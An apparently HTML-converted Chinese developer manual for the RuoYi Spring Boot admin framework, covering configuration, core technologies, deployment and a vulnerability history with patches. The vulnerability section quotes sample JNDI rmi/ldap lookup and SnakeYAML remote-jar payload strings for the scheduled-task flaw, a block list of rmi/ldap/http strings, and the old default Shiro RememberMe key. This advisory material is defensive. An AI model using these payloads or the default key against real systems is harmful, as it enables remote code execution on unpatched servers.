# RuoYi开发手册

> 本文档由HTML自动转换生成

## 介绍

# RuoYi

基于SpringBoot、Shiro、Mybatis的权限后台管理系统

 [![star](https://gitee.com/y_project/RuoYi/badge/star.svg)](https://gitee.com/y_project/RuoYi/stargazers)

提示

一直想做一款后台管理系统，看了很多优秀的开源项目但是发现没有合适的。于是利用空闲休息时间开始自己写了一套后台系统。如此有了若依。

RuoYi从3.0开始，进行模块拆分，将原先的单应用转变为多模块，如需单应用，请移步 [RuoYi-fast](https://github.com/yangzongzhuan/RuoYi-fast) `(保持同步更新)`，如需其他版本，请移步 [项目扩展](document/xmkz.html) `(不定时更新)`

如需Vue分离版本，请移步 [RuoYi-Vue](https://gitee.com/y_project/RuoYi-Vue)，如需Cloud微服务版本，请移步 [RuoYi-Cloud](https://gitee.com/y_project/RuoYi-Cloud)

**RuoYi** 是一个后台管理系统，基于经典技术组合（Spring Boot、Apache Shiro、MyBatis、Thymeleaf）主要目的让开发者注重专注业务，降低技术难度，从而节省人力成本，缩短项目周期，提高软件安全质量。

**在线体验**

 * 若依官网：[http://ruoyi.vip](http://ruoyi.vip/)
 * 演示地址：[http://demo.ruoyi.vip](http://demo.ruoyi.vip/)
 * 代码下载：[https://gitee.com/y_project/RuoYi](https://gitee.com/y_project/RuoYi)

**系统需求**

 * JDK >= 1.8
 * MySQL >= 5.7
 * Maven >= 3.0

**技术交流群（[RuoYi](https://gitee.com/y_project/RuoYi)不分离版本）**

 * ~~1389287（1群）~~ 、 ~~1679294（2群）~~ 、~~1529866（3群）~~ 、 ~~1772718（4群）~~ 、 ~~1366522（5群）~~ 、 ~~1382251（6群）~~ 、 ~~1145125（7群）~~ 、 ~~86752435（8群）~~ 、 ~~134072510（9群）~~ 、 ~~210336300（10群）~~ 、 ~~339522636（11群）~~ 、 ~~130035985（12群）~~ 、 ~~143151071（13群）~~ 、~~158781320（14群）~~ 、~~201531282（15群）~~ 、~~101526938（16群）~~ 、~~264355400（17群）~~ 、~~298522656（18群）~~ 、~~139845794（19群）~~ 、213650505（20群）

---

## 项目介绍

## 文件结构

 com.ruoyi
 ├── common // 工具类
 │ └── annotation // 自定义注解
 │ └── config // 全局配置
 │ └── constant // 通用常量
 │ └── core // 核心控制
 │ └── enums // 通用枚举
 │ └── exception // 通用异常
 │ └── json // JSON数据处理
 │ └── utils // 通用类处理
 │ └── xss // XSS过滤处理
 ├── framework // 框架核心
 │ └── aspectj // 注解实现
 │ └── config // 系统配置
 │ └── datasource // 数据权限
 │ └── interceptor // 拦截器
 │ └── manager // 异步处理
 │ └── shiro // 权限控制
 │ └── web // 前端控制
 ├── ruoyi-generator // 代码生成（不用可移除）
 ├── ruoyi-quartz // 定时任务（不用可移除）
 ├── ruoyi-system // 系统代码
 ├── ruoyi-admin // 后台服务
 ├── ruoyi-xxxxxx // 其他模块

## 配置文件

 * 通用配置 `application.yml`

# 项目相关配置

 ruoyi:

# 名称

 name: RuoYi

# 版本

 version: 4.6.0

# 版权年份

 copyrightYear: 2021

# 实例演示开关

 demoEnabled: true

# 文件路径 示例（ Windows配置D:/ruoyi/uploadPath，Linux配置 /home/ruoyi/uploadPath）

 profile: D:/ruoyi/uploadPath

# 获取ip地址开关

 addressEnabled: false

# 开发环境配置

 server:

# 服务器的HTTP端口，默认为80

 port: 80
 servlet:

# 应用的访问路径

 context-path: /
 tomcat:

# tomcat的URI编码

 uri-encoding: UTF-8

# tomcat最大线程数，默认为200

 max-threads: 800

# Tomcat启动初始化的线程数，默认值25

 min-spare-threads: 30

# 日志配置

 logging:
 level:
 com.ruoyi: debug
 org.springframework: warn

# 用户配置

 user:
 password:

# 密码错误{maxRetryCount}次锁定10分钟

 maxRetryCount: 5

# Spring配置

 spring:

# 模板引擎

 thymeleaf:
 mode: HTML
 encoding: utf-8

# 禁用缓存

 cache: false

# 资源信息

 messages:

# 国际化资源文件路径

 basename: static/i18n/messages
 jackson:
 time-zone: GMT+8
 date-format: yyyy-MM-dd HH:mm:ss
 profiles:
 active: druid

# 文件上传

 servlet:
 multipart:

# 单个文件大小

 max-file-size: 10MB

# 设置总上传的文件大小

 max-request-size: 20MB

# 服务模块

 devtools:
 restart:

# 热部署开关

 enabled: true

# MyBatis

 mybatis:

# 搜索指定包别名

 typeAliasesPackage: com.ruoyi.**.domain

# 配置mapper的扫描，找到所有的mapper.xml映射文件

 mapperLocations: classpath*:mapper/**/*Mapper.xml

# 加载全局的配置文件

 configLocation: classpath:mybatis/mybatis-config.xml

# PageHelper分页插件

 pagehelper:
 helperDialect: mysql
 reasonable: true
 supportMethodsArguments: true
 params: count=countSql

# Shiro

 shiro:
 user:

# 登录地址

 loginUrl: /login

# 权限认证失败地址

 unauthorizedUrl: /unauth

# 首页地址

 indexUrl: /index

# 验证码开关

 captchaEnabled: true

# 验证码类型 math 数组计算 char 字符

 captchaType: math
 cookie:

# 设置Cookie的域名 默认空，即当前访问的域名

 domain:

# 设置cookie的有效访问路径

 path: /

# 设置HttpOnly属性

 httpOnly: true

# 设置Cookie的过期时间，天为单位

 maxAge: 30

# 设置密钥，务必保持唯一性（生成方式，直接拷贝到main运行即可）KeyGenerator keygen = KeyGenerator.getInstance("AES"); SecretKey deskey = keygen.generateKey(); System.out.println(Base64.encodeToString(deskey.getEncoded()));

 cipherKey: zSyK5Kp6PZAAjlT+eeNMlg==
 session:

# Session超时时间，-1代表永不过期（默认30分钟）

 expireTime: 30

# 同步session到数据库的周期（默认1分钟）

 dbSyncPeriod: 1

# 相隔多久检查一次session的有效性，默认就是10分钟

 validationInterval: 10

# 同一个用户最大会话数，比如2的意思是同一个账号允许最多同时两个人登录（默认-1不限制）

 maxSession: -1

# 踢出之前登录的/之后登录的用户，默认踢出之前登录的用户

 kickoutAfter: false

# 防止XSS攻击

 xss:

# 过滤开关

 enabled: true

# 排除链接（多个用逗号分隔）

 excludes: /system/notice/*

# 匹配链接

 urlPatterns: /system/*,/monitor/*,/tool/*

# Swagger配置

 swagger:

# 是否开启swagger

 enabled: true

 * 数据源配置 `application-druid.yml`

# 数据源配置

 spring:
 datasource:
 type: com.alibaba.druid.pool.DruidDataSource
 driverClassName: com.mysql.cj.jdbc.Driver
 druid:

# 主库数据源

 master:
 url: jdbc:mysql://localhost:3306/ry?useUnicode=true&characterEncoding=utf8&zeroDateTimeBehavior=convertToNull&useSSL=true&serverTimezone=GMT%2B8
 username: root
 password: password

# 从库数据源

 slave:

# 从数据源开关/默认关闭

 enabled: false
 url:
 username:
 password:

# 初始连接数

 initialSize: 5

# 最小连接池数量

 minIdle: 10

# 最大连接池数量

 maxActive: 20

# 配置获取连接等待超时的时间

 maxWait: 60000

# 配置间隔多久才进行一次检测，检测需要关闭的空闲连接，单位是毫秒

 timeBetweenEvictionRunsMillis: 60000

# 配置一个连接在池中最小生存的时间，单位是毫秒

 minEvictableIdleTimeMillis: 300000

# 配置一个连接在池中最大生存的时间，单位是毫秒

 maxEvictableIdleTimeMillis: 900000

# 配置检测连接是否有效

 validationQuery: SELECT 1 FROM DUAL
 testWhileIdle: true
 testOnBorrow: false
 testOnReturn: false
 webStatFilter:
 enabled: true
 statViewServlet:
 enabled: true

# 设置白名单，不填则允许所有访问

 allow:
 url-pattern: /druid/*

# 控制台管理用户名和密码

 login-username:
 login-password:
 filter:
 stat:
 enabled: true

# 慢SQL记录

 log-slow-sql: true
 slow-sql-millis: 1000
 merge-sql: true
 wall:
 config:
 multi-statement-allow: true

 * 代码生成配置 `generator.yml`

# 代码生成

 gen:

# 作者

 author: ruoyi

# 默认生成包路径 system 需改成自己的模块名称 如 system monitor tool

 packageName: com.ruoyi.system

# 自动去除表前缀，默认是false

 autoRemovePre: false

# 表前缀（生成类名不会包含表前缀，多个用逗号分隔）

 tablePrefix: sys_

## 核心技术

### SpringBoot框架

1、介绍
`Spring Boot`是一款开箱即用框架，提供各种默认配置来简化项目配置。让我们的`Spring`应用变的更轻量化、更快的入门。 在主程序执行`main`函数就可以运行。你也可以打包你的应用为`jar`并通过使用`java -jar`来运行你的Web应用。它遵循"约定优先于配置"的原则， 使用`SpringBoot`只需很少的配置，大部分的时候直接使用默认的配置即可。同时可以与`Spring Cloud`的微服务无缝结合。

提示

`Spring Boot2.x`版本环境要求必须是`jdk8`或以上版本，服务器`Tomcat8`或以上版本

2、优点

 * 使编码变得简单： 推荐使用注解。
 * 使配置变得简单： 自动配置、快速集成新技术能力 没有冗余代码生成和XML配置的要求
 * 使部署变得简单： 内嵌Tomcat、Jetty、Undertow等web容器，无需以war包形式部署
 * 使监控变得简单： 提供运行时的应用监控
 * 使集成变得简单： 对主流开发框架的无配置集成。
 * 使开发变得简单： 极大地提高了开发快速构建项目、部署效率。

### Shiro安全控制

1、介绍
Apache Shiro是Java的一个安全框架。Shiro可以帮助我们完成：认证、授权、加密、会话管理、与Web集成、缓存等。其不仅可以用在 JavaSE环境，也可以用在 JavaEE 环境。

2、优点

 * 易于理解的 Java Security API
 * 简单的身份认证，支持多种数据源
 * 对角色的简单的授权，支持细粒度的授权
 * 不跟任何的框架或者容器捆绑，可以独立运行

3、特性
`Authentication`身份认证/登录，验证用户是不是拥有相应的身份
`Authorization`授权，即验证权限，验证某个已认证的用户是否拥有某个权限，即判断用户是否能做事情 `SessionManagement`会话管理，即用户登录后就是一次会话，在没有退出之前，它的所有信息都在会话中
`Cryptography`加密，保护数据的安全性，如密码加密存储到数据库，而不是明文存储
`Caching`缓存，比如用户登录后，其用户信息，拥有的角色/权限不必每次去查，提高效率
`Concurrency`Shiro支持多线程应用的并发验证，即如在一个线程中开启另一个线程，能把权限自动传播过去
`Testing`提供测试支持
`RunAs`允许一个用户假装为另一个用户（如果他们允许）的身份进行访问
`RememberMe`记住我，这是非常常见的功能，即一次登录后，下次再来的话不用登录了

4、架构
`Subject`主体，代表了当前的“用户”，这个用户不一定是一个具体的人，与当前应用交互的任何东西都是Subject，如网络爬虫， 机器人等；即一个抽象概念；所有Subject都绑定到SercurityManager，与Subject的所有交互都会委托给SecurityManager；可以把Subject认为是一个门面；SecurityManager才是实际的执行者
`SecurityManage`安全管理器；即所有与安全有关的操作都会与SecurityManager交互；且它管理着所有Subject； 可以看出它是Shiro的核心，它负责与后边介绍的其他组件进行交互
`Realm`域，Shiro从Realm获取安全数据（如用户，角色，权限），就是说SecurityManager要验证用户身份， 那么它需要从Realm获取相应的用户进行比较以确定用户身份是否合法；也需要从Realm得到用户相应的角色/权限进行验证用户是否能进行操作；可以有1个或多个Realm，我们一般在应用中都需要实现自己的Realm
`SessionManager`如果写过Servlet就应该知道Session的概念，Session需要有人去管理它的生命周期，这个组件就是SessionManager
`SessionDAO`DAO大家都用过，数据库访问对象，用于会话的CRUD，比如我们想把Session保存到数据库，那么可以实现自己的SessionDAO，也可以写入缓存，以提高性能
`CacheManager`缓存控制器，来管理如用户，角色，权限等的缓存的；因为这些数据基本上很少去改变，放到缓存中后可以提高访问的性能

应用代码通过Subject来进行认证和授权，而Subject又委托给SecurityManager； 我们需要给Shrio的SecurityManager注入Realm，从而让SecurityManager能得到合法的用户及其权限进行判断，Shiro不提供维护用户/权限，而是通过Realm让开发人员自己注入。

`Shiro不会去维护用户，维护权限；这些需要自己去设计/提供；然后通过相应的接口注入给Shiro即可`

### Thymeleaf模板

1、介绍
Thymeleaf是一个用于Web和独立Java环境的模板引擎，能够处理HTML、XML、JavaScript、CSS甚至纯文本。能轻易的与Spring MVC等Web框架进行集成作为Web应用的模板引擎。 与其它模板引擎（比如FreeMaker）相比，Thymeleaf最大的特点是能够直接在浏览器中打开并正确显示模板页面，而不需要启动整个Web应用（更加方便前后端分离，比如方便类似VUE前端设计页面），抛弃JSP吧。 Thymeleaf 3.0是一个完全彻底重构的模板引擎，极大的减少内存占用和提升性能和并发性，避免v2.1版因大量的输出标记的集合产生的资源占用。 Thymeleaf 3.0放弃了大多数面向DOM的处理机制，变成了一个基于事件的模板处理器，它通过处理模板标记或文本并立即生成其输出，甚至在新事件之前响应模板解析器/缓存事件。Thymeleaf是Spring Boot官方的推荐使用模板。

2、优点

 * 国际化支持非常简单
 * 语法简单，功能强大。内置大量常用功能，使用非常方便
 * 可以很好的和Spring集成
 * 静态html嵌入标签属性，浏览器可以直接打开模板文件，便于前后端联调
 * Spring Boot 官方推荐，用户群广

---

## 快速开始

# 快速了解

## 项目简介

RuoYi是一款基于SpringBoot+Bootstrap的极速后台开发框架。

 * RuoYi 官网地址：[http://ruoyi.vip](http://ruoyi.vip/)
 * RuoYi 在线文档：[http://doc.ruoyi.vip](http://doc.ruoyi.vip/)
 * RuoYi 源码下载：[https://gitee.com/y_project/RuoYi](https://gitee.com/y_project/RuoYi)
 * RuoYi 在线提问：[https://gitee.com/y_project/RuoYi/issues](https://gitee.com/y_project/RuoYi/issues)
 * RuoYi 博客：[https://www.oschina.net/p/ruoyi](https://www.oschina.net/p/ruoyi)
 * QQ 群号： 1389287、1679294、1529866、1772718、1366522、1382251、1145125、86752435、134072510、210336300、339522636、130035985、143151071、158781320、201531282、101526938、264355400、298522656、139845794、213650505

RuoYi 是一个 Java EE 企业级快速开发平台，基于经典技术组合（Spring Boot、Apache Shiro、MyBatis、Thymeleaf、Bootstrap），内置模块如：部门管理、角色用户、菜单及按钮授权、数据权限、系统参数、日志管理、通知公告等。在线定时任务配置；支持集群，支持多数据源，支持分布式事务。

## 主要特性

 * 完全响应式布局（支持电脑、平板、手机等所有主流设备）
 * 强大的一键生成功能（包括控制器、模型、视图、菜单等）
 * 支持多数据源，简单配置即可实现切换。
 * 支持按钮及数据权限，可自定义部门数据权限。
 * 对常用js插件进行二次封装，使js代码变得简洁，更加易维护
 * 完善的XSS防范及脚本过滤，彻底杜绝XSS攻击
 * Maven多项目依赖，模块及插件分项目，尽量松耦合，方便模块升级、增减模块。
 * 国际化支持，服务端及客户端支持
 * 完善的日志记录体系简单注解即可实现
 * 支持服务监控，数据监控，缓存监控功能。

## 技术选型

**1、系统环境**

 * Java EE 8
 * Servlet 3.0
 * Apache Maven 3

**2、主框架**

 * Spring Boot 2.2.x
 * Spring Framework 5.2.x
 * Apache Shiro 1.7

**3、持久层**

 * Apache MyBatis 3.5.x
 * Hibernate Validation 6.0.x
 * Alibaba Druid 1.2.x

**4、视图层**

 * Bootstrap 3.3.7
 * Thymeleaf 3.0.x

## 内置功能

 * 用户管理：用户是系统操作者，该功能主要完成系统用户配置。
 * 部门管理：配置系统组织机构（公司、部门、小组），树结构展现支持数据权限。
 * 岗位管理：配置系统用户所属担任职务。
 * 菜单管理：配置系统菜单，操作权限，按钮权限标识等。
 * 角色管理：角色菜单权限分配、设置角色按机构进行数据范围权限划分。
 * 字典管理：对系统中经常使用的一些较为固定的数据进行维护。
 * 参数管理：对系统动态配置常用参数。
 * 通知公告：系统通知公告信息发布维护。
 * 操作日志：系统正常操作日志记录和查询；系统异常信息日志记录和查询。
 * 登录日志：系统登录日志记录查询包含登录异常。
 * 在线用户：当前系统中活跃用户状态监控。
 * 定时任务：在线（添加、修改、删除)任务调度包含执行结果日志。
 * 代码生成：前后端代码的生成（java、html、xml、sql)支持CRUD下载 。
 * 系统接口：根据业务代码自动生成相关的api接口文档。
 * 服务监控：监视当前系统CPU、内存、磁盘、堆栈等相关信息。
 * 缓存监控：对系统的缓存查询，查看、清理等操作。
 * 在线构建器：拖动表单元素生成相应的HTML代码。
 * 连接池监视：监视当期系统数据库连接池状态，可进行分析SQL找出系统性能瓶颈。

## 历史漏洞

 * 存在系统安全漏洞 `RuoYi [= v4.7.1`

在`<= thymeleaf-spring5:3.0.12`组件中，`thymeleaf`结合模板注入中的特定场景可能会导致远程代码执行。详细描述参见 <https://github.com/thymeleaf/thymeleaf-spring/issues/256](= v4.7.1`

在`<= thymeleaf-spring5:3.0.12`组件中，`thymeleaf`结合模板注入中的特定场景可能会导致远程代码执行。详细描述参见 <https://github.com/thymeleaf/thymeleaf-spring/issues/256)

添加代码到`pom.xml`依赖升级处理，防止远程代码执行漏洞。

 <thymeleaf.version>3.0.14.RELEASE</thymeleaf.version>

 <dependency>
 	<groupId>org.thymeleaf</groupId>
 	<artifactId>thymeleaf-spring5</artifactId>
 	<version>${thymeleaf.version}</version>
 </dependency>

 <dependency>
 	<groupId>org.thymeleaf</groupId>
 	<artifactId>thymeleaf</artifactId>
 	<version>${thymeleaf.version}</version>
 </dependency>

在`[= log4j2:2.17.0`组件中，`log4j2`存在远程代码执行和不受控制的递归漏洞。详细描述参见 <https://gitee.com/y_project/RuoYi/issues/I4LW93](= log4j2:2.17.0`组件中，`log4j2`存在远程代码执行和不受控制的递归漏洞。详细描述参见 <https://gitee.com/y_project/RuoYi/issues/I4LW93)

添加代码到`pom.xml`依赖升级处理，防止远程代码执行和不受控制的递归漏洞。

 <log4j2.version>2.17.1</log4j2.version>

 <dependency>
 	<groupId>org.apache.logging.log4j</groupId>
 	<artifactId>log4j-api</artifactId>
 	<version>${log4j2.version}</version>
 </dependency>

 <dependency>
 	<groupId>org.apache.logging.log4j</groupId>
 	<artifactId>log4j-to-slf4j</artifactId>
 	<version>${log4j2.version}</version>
 </dependency>

在用户管理页面，导入用户`xlsx`数据内容存在被`XSS`注入的风险，需要在提交时进行数据内容校验。完整代码提交。[自定义xss校验注解实现，防止用户导入Xss风险漏洞](https://gitee.com/y_project/RuoYi/commit/5587d39d42b9d642ed44acc56e2d7bc3adf3a037)

找到`SysUser.java`类，然后实体类新增`@Xss`注解进行校验（关键代码）

 @Xss(message = "登录账号不能包含脚本字符")
 public String getLoginName()
 {
 	return loginName;
 }

 @Xss(message = "用户昵称不能包含脚本字符")
 public String getUserName()
 {
 	return userName;
 }

找到`SysUserServiceImpl.java`类，然后修改导入用户数据方法，增加实体类校验（关键代码）

 @Autowired
 protected Validator validator;

 if (StringUtils.isNull(u))
 {
 BeanValidators.validateWithException(validator, user);
 ......................................................
 }
 else if (isUpdateSupport)
 {
 BeanValidators.validateWithException(validator, user);
 ......................................................
 }

在代码生成页面，创建表功能存在`SQL`注入漏洞风险（这个功能只有admin用户才能操作），可以在创建表时填入一些SQL注入代码，需要在创建前进行语法校验。完整代码提交。[代码生成创建表检查关键字，防止注入风险](https://gitee.com/y_project/RuoYi/commit/452da5caebf52b0e690a634f47cc7e538155ec24)

找到`GenController.java`类，然后修改创建表方法。增加`SQL`关键字校验（关键代码）

 public AjaxResult create(String sql)
 {
 	try
 	{
 		SqlUtil.filterKeyword(sql);
 		...........................
 		return AjaxResult.success();
 	}
 	catch (Exception e)
 	{
 		logger.error(e.getMessage(), e);
 		return AjaxResult.error("创建表结构异常[" + e.getMessage() + "]");
 	}
 }

解决方案：上述漏洞可以升级`RuoYi`版本到`4.7.2`，或按示例进行操作，防止出现系统安全漏洞。

 * 存在远程执行漏洞 `RuoYi <= v4.6.2`

漏洞详细：

定时任务存在反序列化漏洞利用点，可以通过发送`rmi`、`http`、`ldap`请求，完成命令执行攻击。

如目标字符串具体内容`rmi`：`org.springframework.jndi.JndiLocatorDelegate.lookup('rmi://127.0.0.1:1099/refObj')`

如目标字符串具体内容`ldap(s)`：`javax.naming.InitialContext.lookup('ldap://127.0.0.1:9999/#Exploit')`

如目标字符串具体内容`http(s)`：`org.yaml.snakeyaml.Yaml.load('!!javax.script.ScriptEngineManager [!!java.net.URLClassLoader [[!!java.net.URL ["http://127.0.0.1/poc/yaml-payload.jar"]]]]')`

新增/修改定时任务`SysJobController.java`示例代码（屏蔽`rmi`、`ldap`、`http(s)`目标字符串）

 else if (StringUtils.containsIgnoreCase(job.getInvokeTarget(), Constants.LOOKUP_RMI))
 {
 	return error("新增任务'" + job.getJobName() + "'失败，目标字符串不允许'rmi'调用");
 }
 else if (StringUtils.containsAnyIgnoreCase(job.getInvokeTarget(), new String[] { Constants.LOOKUP_LDAP, Constants.LOOKUP_LDAPS }))
 {
 	return error("新增任务'" + job.getJobName() + "'失败，目标字符串不允许'ldap(s)'调用");
 }
 else if (StringUtils.containsAnyIgnoreCase(job.getInvokeTarget(), new String[] { Constants.HTTP, Constants.HTTPS }))
 {
 	return error("新增任务'" + job.getJobName() + "'失败，目标字符串不允许'http(s)'调用");
 }
 else if (StringUtils.containsAnyIgnoreCase(job.getInvokeTarget(), Constants.JOB_ERROR_STR))
 {
 	return error("新增任务'" + job.getJobName() + "'失败，目标字符串存在违规");
 }
 else if (!ScheduleUtils.whiteList(job.getInvokeTarget()))
 {
 	return error("新增任务'" + job.getJobName() + "'失败，目标字符串不在白名单内");
 }

解决方案：升级`RuoYi`版本到 `> 4.6.2`，或者添加示例代码处理，防止注入漏洞。

 * 存在SQL注入漏洞 `RuoYi <= v4.6.1`

`Mybatis`配置中使用了`$`所以会存在`sql`注入漏洞。

漏洞详细：

1、`SysDeptMapper.xml`中的`updateParentDeptStatus`节点使用了`${ancestors}`，修改相关逻辑。转成数组方式修改部门状态。

 /**
 * 修改该部门的父级部门状态
 *
 * @param dept 当前部门
 */
 private void updateParentDeptStatusNormal(Dept dept)
 {
 	String ancestors = dept.getAncestors();
 	Long[] deptIds = Convert.toLongArray(ancestors);
 	deptMapper.updateDeptStatusNormal(deptIds);
 }

2、数据权限相关使用了`${params.dataScope}`，`DataScopeAspect.java`数据过滤处理时添加`clearDataScope`拼接权限`sql`前先清空`params.dataScope`参数防止注入。

 public class DataScopeAspect
 {
 ......
 	@Before("dataScopePointCut()")
 	public void doBefore(JoinPoint point) throws Throwable
 	{
 		clearDataScope(point);
 		handleDataScope(point);
 	}

 	private void clearDataScope(final JoinPoint joinPoint)
 	{
 		Object params = joinPoint.getArgs()[0];
 		if (StringUtils.isNotNull(params) && params instanceof BaseEntity)
 		{
 			BaseEntity baseEntity = (BaseEntity) params;
 			baseEntity.getParams().put(DATA_SCOPE, "");
 		}
 	}
 	......
 }

解决方案：升级`RuoYi`版本到 `>=4.6.2`，或者添加示例代码处理，防止注入漏洞。

 * 任意文件下载漏洞 `RuoYi <= v4.5.0`

任意文件下载漏洞，正常的利用手段是下载服务器文件，如脚本代码，服务器配置或者是系统配置等等。可以利用`../`来逐层猜测路径。

网站由于业务需求，往往需要提供文件查看或文件下载功能，但若对用户查看或下载的文件不做限制，则恶意用户就能够查看或下载任意敏感文件，这就是文件查看与下载漏洞。

检测漏洞：`CommonController.java`，`/common/download/resource`接口是否包含`checkAllowDownload`用于检查文件是否可下载，如果没有此方法则需要修改，防止被下载关键信息。

解决方案：升级`RuoYi`版本到 `>=4.5.1`，或者重新添加文件下载检查，防止任意文件下载。

 /**
 * 本地资源通用下载
 */
 @GetMapping("/common/download/resource")
 public void resourceDownload(String resource, HttpServletRequest request, HttpServletResponse response)
 		throws Exception
 {
 	try
 	{
 		if (!FileUtils.checkAllowDownload(resource))
 		{
 			throw new Exception(StringUtils.format("资源文件({})非法，不允许下载。 ", resource));
 		}
 		// 本地资源路径
 		String localPath = Global.getProfile();
 		// 数据库资源地址
 		String downloadPath = localPath + StringUtils.substringAfter(resource, Constants.RESOURCE_PREFIX);
 		// 下载名称
 		String downloadName = StringUtils.substringAfterLast(downloadPath, "/");
 		response.setContentType(MediaType.APPLICATION_OCTET_STREAM_VALUE);
 		FileUtils.setAttachmentResponseHeader(response, downloadName);
 		FileUtils.writeBytes(downloadPath, response.getOutputStream());
 	}
 	catch (Exception e)
 	{
 		log.error("下载文件失败", e);
 	}
 }

 /**
 * 检查文件是否可下载
 *
 * @param resource 需要下载的文件
 * @return true 正常 false 非法
 */
 public static boolean checkAllowDownload(String resource)
 {
 	// 禁止目录上跳级别
 	if (StringUtils.contains(resource, ".."))
 	{
 		return false;
 	}

 	// 检查允许下载的文件规则
 	if (ArrayUtils.contains(MimeTypeUtils.DEFAULT_ALLOWED_EXTENSION, FileTypeUtils.getFileType(resource)))
 	{
 		return true;
 	}

 	// 不在允许下载的文件规则
 	return false;
 }

 * Spring Framework反射型文件下载漏洞 `RuoYi < v4.5.0`

VMware Tanzu发布安全公告，在Spring Framework版本5.2.0-5.2.8、5.1.0-5.1.17、5.0.0-5.0.18、4.3.0-4.3.28和较旧的不受支持的版本中，公布了一个存在于Spring Framework中的反射型文件下载（Reflected File Download,RFD）漏洞（CVE-2020-5421）。

CVE-2020-5421漏洞可通过jsessionid路径参数，绕过防御RFD攻击的保护。攻击者通过向用户发送带有批处理脚本扩展名的URL，使用户下载并执行文件，从而危害系统。VMware Tanzu官方已发布修复漏洞的新版本。

解决方案：升级`spring-boot-starter`版本到 `>=2.1.17`。

 * Shiro阻止权限绕过漏洞 `RuoYi < v4.4.0`

Shiro < 1.6.0 版本存在一处权限绕过漏洞，由于 `shiro` 在处理 `url` 时与 `spring` 存在差异，处理身份验证请求时出错导致依然存在身份校验绕过漏洞，远程攻击者可以发送特制的 HTTP 请求，绕过身份验证过程并获得对应用程序的未授权访问。

检测漏洞：`pom.xml` `Shiro < 1.6.0` 则版本存在漏洞。

解决方案：升级版本到 `>=1.6.0`。

 * 命令执行漏洞 `RuoYi <= v4.3.0`

若依管理系统使用了Apache Shiro，Shiro 提供了记住我（RememberMe）的功能，下次访问时无需再登录即可访问。系统将密钥硬编码在代码里，且在官方文档中并没有强调修改该密钥，导致框架使用者大多数都使用了默认密钥。攻击者可以构造一个恶意的对象，并且对其序列化、AES加密、base64编码后，作为cookie的rememberMe字段发送。Shiro将rememberMe进行解密并且反序列化，最终造成反序列化漏洞，进而在目标机器上执行任意命令。

检测漏洞：`ShiroConfig.java` 是否包含 `fCq+/xW488hMTCD+cmJ3aQ==`，如果是使用的默认密钥则需要修改，防止被执行命令攻击。

解决方案：升级版本到 `>=v.4.3.1`，并且重新生成一个新的秘钥替换`cipherKey`，保证唯一且不要泄漏。

## 环境部署

## 准备工作

 JDK >= 1.8 (推荐1.8版本)
 Mysql >= 5.7.0 (推荐5.7版本)
 Maven >= 3.0

## 运行系统

1、前往`Gitee`下载页面([https://gitee.com/y_project/RuoYi](https://gitee.com/y_project/RuoYi))下载解压到工作目录
2、导入到`Eclipse`，菜单 `File` -> `Import`，然后选择 `Maven` -> `Existing Maven Projects`，点击 `Next`> 按钮，选择工作目录，然后点击 `Finish` 按钮，即可成功导入。
`Eclipse`会自动加载`Maven`依赖包，初次加载会比较慢（根据自身网络情况而定）
3、创建数据库`ry`并导入数据脚本`ry_2021xxxx.sql`，`quartz.sql`
4、打开项目运行`com.ruoyi.RuoYiApplication.java`，出现如下图表示启动成功。

 (♥◠‿◠)ﾉﾞ 若依启动成功 ლ(´ڡ`ლ)ﾞ
 .-------. ____ __
 | _ _ \ \ \ / /
 | ( ' ) | \ _. / '
 |(_ o _) / _( )_ .'
 | (_,_).' __ ___(_ o _)'
 | |\ \ | || |(_,_)'
 | | \ `' /| `-' /
 | | \ / \ /
 ''-' `'-' `-..-'

5、打开浏览器，输入：([http://localhost:80](http://localhost/)) （默认账户/密码 `admin/admin123`）
若能正确展示登录页面，并能成功登录，菜单及页面展示正常，则表明环境搭建成功

建议使用`Git`克隆，因为克隆的方式可以和`RuoYi`随时保持更新同步。使用`Git`命令克隆

 git clone https://gitee.com/y_project/RuoYi.git

## 必要配置

 * 修改数据库连接，编辑`resources`目录下的`application-druid.yml`

## 部署系统

 * 打包工程文件

在`ruoyi`项目的`bin`目录下执行`package.bat`打包Web工程，生成war/jar包文件。
然后会在项目下生成`target`文件夹包含`war`或`jar`

提示

多模块版本会生成在`ruoyi/ruoyi-admin`模块下`target`文件夹

 * 部署工程文件

1、jar部署方式
使用命令行执行：`java –jar ruoyi.jar` 或者执行脚本：`ruoyi/bin/run.bat`

2、war部署方式
`ruoyi/pom.xml`中的`packaging`修改为`war`，放入`tomcat`服务器`webapps`

 <packaging>war</packaging>

提示

多模块版本在`ruoyi/ruoyi-admin`模块下修改`pom.xml`

 * `SpringBoot`去除内嵌`Tomcat`（PS：此步骤不重要，因为不排除也能在容器中部署`war`）

 <dependency>
 	<groupId>org.springframework.boot</groupId>
 	<artifactId>spring-boot-starter-web</artifactId>
 	<exclusions>
 		<exclusion>
 			<groupId>org.springframework.boot</groupId>
 			<artifactId>spring-boot-starter-tomcat</artifactId>
 		</exclusion>
 	</exclusions>
 </dependency>

 <exclusions>
 	<exclusion>
 		<artifactId>spring-boot-starter-tomcat</artifactId>
 		<groupId>org.springframework.boot</groupId>
 	</exclusion>
 </exclusions>

## 常见问题

 1. 如果使用`Mac`需要修改`application.yml`文件路径`profile`
 2. 如果使用`Linux` 提示表不存在，设置大小写敏感配置在`/etc/my.cnf`添加`lower_case_table_names=1`，重启MYSQL服务
 3. 如果提示当前权限不足，无法写入文件请检查`application.yml`中的`profile`路径或`logback.xml`中的`log.path`路径是否有可读可写操作权限

如遇到无法解决的问题请到[Issues](https://gitee.com/y_project/RuoYi/issues)反馈，会不定时进行解答。

---

## 启动说明

# 前端手册

## 前端组件

若依封装了一些常用的JS组件方法。

名称 | 代码 | 介绍
---|---|---
表格 | $.table | 表格封装处理
表格树 | $.treeTable | 表格树封装处理
表单 | $.form | 表单封装处理
弹出层 | $.modal | 弹出层封装处理
操作 | $.operate | 操作封装处理
校验 | $.validate | 校验封装处理
树插件 | $.tree | 树插件封装处理
通用方法 | $.common | 通用方法封装处理

## 通用方法

### 表格方法

方法 | 参数 | 介绍
---|---|---
$.table.init(); | options（选项参数） | 初始化表格参数
$.table.search(); | formId（表单ID, 表格ID, 追加数据） | 搜索-默认第一个form
$.table.exportExcel(); | formId（表单ID） | 导出-默认第一个form
$.table.importExcel(); | formId（表单ID） | 导入-默认importForm
$.table.importTemplate(); | formId（表单ID） | 模板下载
$.table.refresh(); | 无 | 刷新表格
$.table.selectColumns(); | column（查询列值） | 查询表格指定列值
$.table.selectFirstColumns(); | 无 | 查询表格首列值
$.table.destroy(); | tableId（表格ID） | 销毁表格-默认options.id
$.table.serialNumber(); | index（序号） | 序列号生成
